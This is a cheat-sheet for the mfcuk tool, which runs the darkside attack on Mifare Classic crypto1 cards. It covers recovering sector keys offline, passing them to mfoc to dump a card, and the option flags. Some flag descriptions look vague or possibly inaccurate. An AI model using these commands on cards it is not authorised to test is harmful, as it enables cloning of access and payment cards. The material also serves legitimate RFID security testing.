# Introduction
+ mfcuk ("Mifare Classic Darkside") implements the darkside attack: it exploits a specific flaw in the Mifare Classic crypto1 cipher's weak/random Nonce generation.
+ Slowly gathers parity bits and recovers a valid authentication key from a single sector, entirely offline, with no key previously needed.
+ Usually the first attempt on an old Mifare Classic card locked with unknown keys; if darkside doesn't fly, fall back to `mfoc` nested auth.

# Commands
1. **Darkside attack to recover a key from a sector/block:**
```bash
$ mfcuk -C -R 0:A -v 3
```
+ `-C` continuous mode, `-R 0:A` recovers Key A of Sector 0; variadic verbose `-v 3`.

2. **Typical real-life workflow (all sectors, then dump):**
```bash
$ mfcuk -C -R 0:A -v 3
$ mfoc -O dump.mfd
```
+ First knock out one known key with mfcuk, then feed it to `mfoc` (which uses known keys to do the nested attack on all remaining sectors).

3. **Save the recovered key to a keyfile:**
```bash
$ mfcuk -C -R 1:B -s 0 -b 4 -M 1 -K mykeys.mfcuk
```
+ Key files let you pass previously recovered keys into future mfoc/mfterm runs.

## Options
+ *-C*        : continuous darkside attack (keeps trying)
+ *-R*        : run, e.g. `0:A` = sector 0, key type A
+ *-v*        : verbose level 0-3
+ *-M*        : mode selection (standard darkside vs. improved variants)
+ *-K*        : key file to save/load recovered keys
+ *-s / -b*   : number of empty-block attempts / delay tweaks (hardware-dependent)

# Notes
+ On Kali: `apt install mfcuk`.
+ On Arch: install via AUR.
+ The darkside attack can take minutes-to-hours depending on card firmware version; enable hardening only if you know what you're doing.
+ If mfcuk stalls, `mfoc -k <recovered_key>` is usually the smoother second half of the attack.
+ Only applies to Mifare Classic (crypto1) cards — DESFire, Ultralight, and other NFC tags are not affected.
